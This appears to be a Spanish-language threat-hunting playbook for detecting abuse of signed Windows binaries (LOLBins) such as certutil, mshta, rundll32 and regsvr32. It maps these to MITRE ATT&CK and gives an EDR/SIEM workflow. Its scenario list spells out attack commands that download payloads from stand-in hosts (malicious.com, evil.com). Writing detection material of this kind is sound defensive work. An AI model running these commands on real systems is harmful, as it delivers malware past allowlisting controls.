---
name: hunting-for-living-off-the-land-binaries
description: Caza proactivamente el abuso del adversario de binarios de sistema legítimos y firmados
  (LOLBins) utilizados para ejecutar cargas útiles maliciosas, descargar archivos o realizar ejecución proxy
  evadiendo listas permitidas de aplicaciones y controles defensivos. Úsese al construir reglas de detección
  de LOLBins para EDR/SIEM o al cazar amenazas de evasión de defensas que involucren binarios de confianza.
domain: cybersecurity
subdomain: threat-hunting
tags:
- threat-hunting
- mitre-attack
- lolbins
- edr
- siem
- proactive-detection
- defense-evasion
d3fend_techniques:
- Executable Denylisting
- Execution Isolation
- File Metadata Consistency Validation
- Application Protocol Command Analysis
- Content Format Conversion
nist_csf:
- DE.CM-01
- DE.AE-02
- DE.AE-07
- ID.RA-05
mitre_attack:
- T1046
- T1057
- T1082
- T1083
- T1027
---

# Caza de Binarios Living-off-the-Land (LOLBins)

## Cuándo Usar

- Al investigar campañas de malware sin archivos que eluden el AV tradicional
- Durante cazas proactivas de amenazas dirigidas a técnicas de evasión de defensas
- Cuando las alertas de EDR se activan por binarios legítimos ejecutando procesos hijos inusuales
- Después de que los informes de inteligencia de amenazas indiquen abuso de LOLBins en campañas activas
- Durante ejercicios de red team/purple team que validen la cobertura de detección para T1218

## Prerrequisitos

- Acceso a telemetría EDR (CrowdStrike, Microsoft Defender for Endpoint, SentinelOne)
- SIEM con registros de creación de procesos (Sysmon Event ID 1, Windows Security 4688)
- Familiaridad con la lista de referencia de LOLBAS Project (`lolbas-project.github.io`)
- Registro de línea de comandos de PowerShell habilitado (Module Logging, Script Block Logging)
- Registros de proxy de red o firewall para correlacionar conexiones salientes

## Flujo de Trabajo

1. **Definir Hipótesis de Caza**: Formule una hipótesis basada en inteligencia de amenazas (p. ej., "Los adversarios usan `certutil.exe` para descargar cargas útiles de segunda etapa desde dominios externos").
2. **Identificar LOLBins Objetivo**: Seleccione binarios específicos de la base de datos LOLBAS Project para cazar, priorizando los acordes al panorama actual (`certutil`, `mshta`, `rundll32`, `regsvr32`, `msiexec`, `wmic`, `cmstp`, `bitsadmin`).
3. **Recopilar Telemetría de Procesos**: Consulte el EDR o SIEM en busca de eventos de creación de procesos que involucren LOLBins objetivo con argumentos de línea de comandos, procesos padre o contextos de ejecución inusuales.
4. **Establecer Línea Base del Comportamiento Normal**: Determine cómo es el uso legítimo de cada LOLBin en su entorno analizando la frecuencia histórica, procesos padre típicos y argumentos estándar.
5. **Identificar Anomalías**: Compare la telemetría actual con las líneas base, marcando ejecuciones con conexiones de red, comandos codificados, rutas inusuales o cadenas de procesos padre-hijo anormales.
6. **Correlacionar y Enriquecer**: Contraste la actividad anómala de LOLBins con registros de red, consultas DNS, eventos de creación de archivos e inteligencia de amenazas.
7. **Documentar e Informar**: Registre los hallazgos, actualice las reglas de detección y cree listas de IOC para el uso malicioso de LOLBins identificado.

## Conceptos Clave

| Concepto | Descripción |
|----------|-------------|
| LOLBin | Binario legítimo del sistema operativo utilizado por atacantes con fines maliciosos |
| LOLBAS Project | Lista comunitaria de LOLBins, LOLLibs y LOLScripts de Windows |
| T1218 | MITRE ATT&CK - Signed Binary Proxy Execution |
| T1218.001 | Compiled HTML File (mshta.exe) |
| T1218.002 | Control Panel (control.exe) |
| T1218.003 | CMSTP |
| T1218.005 | Mshta |
| T1218.010 | Regsvr32 |
| T1218.011 | Rundll32 |
| T1197 | BITS Jobs (bitsadmin.exe) |
| T1140 | Deobfuscate/Decode Files (certutil.exe) |
| Proxy Execution | Uso de binarios de confianza para ejecutar código no confiable |
| Fileless Attack | Ataque que opera principalmente en memoria sin depositar archivos |

## Herramientas y Sistemas

| Herramienta | Propósito |
|-------------|-----------|
| CrowdStrike Falcon | Telemetría EDR y análisis de árboles de procesos |
| Microsoft Defender for Endpoint | Caza avanzada con consultas KQL |
| Splunk | Agregación de registros SIEM y consultas SPL |
| Elastic Security | Reglas de detección e investigación de líneas de tiempo |
| Sysmon | Registro detallado de creación de procesos y red |
| LOLBAS Project | Base de datos de referencia de capacidades de LOLBins |
| Sigma Rules | Formato genérico de reglas de detección para LOLBins |
| Velociraptor | Recolección forense de endpoints y caza |

## Escenarios Comunes

1. **Cargador de Descarga Certutil**: El adversario usa `certutil.exe -urlcache -split -f http://malicious.com/payload.exe` para descargar malware, eludiendo proxies web que permiten tráfico de certutil.
2. **Ejecución HTA con Mshta**: El atacante envía un archivo HTA por correo que ejecuta una carga útil VBScript mediante `mshta.exe`, un binario firmado de Microsoft.
3. **Carga Proxy DLL con Rundll32**: DLL maliciosa cargada mediante `rundll32.exe shell32.dll,ShellExec_RunDLL` para proxificar la ejecución a través de un binario de confianza.
4. **Regsvr32 Squiblydoo**: Archivo SCT remoto ejecutado mediante `regsvr32 /s /n /u /i:http://evil.com/file.sct scrobj.dll` eludiendo listas blancas de aplicaciones.
5. **Persistencia con BITSAdmin**: El adversario crea una tarea de transferencia BITS para descargar y ejecutar cargas útiles repetidamente usando `bitsadmin /transfer`.

## Formato de Salida

```
Hunt ID: TH-LOLBIN-[DATE]-[SEQ]
Hypothesis: [Stated hypothesis]
LOLBins Investigated: [List of binaries]
Time Range: [Start] - [End]
Data Sources: [EDR, Sysmon, SIEM]
Findings:
  - [Finding 1 with evidence]
  - [Finding 2 with evidence]
Anomalies Detected: [Count]
True Positives: [Count]
False Positives: [Count]
IOCs Identified: [List]
Detection Rules Created/Updated: [List]
Recommendations: [Next steps]
```
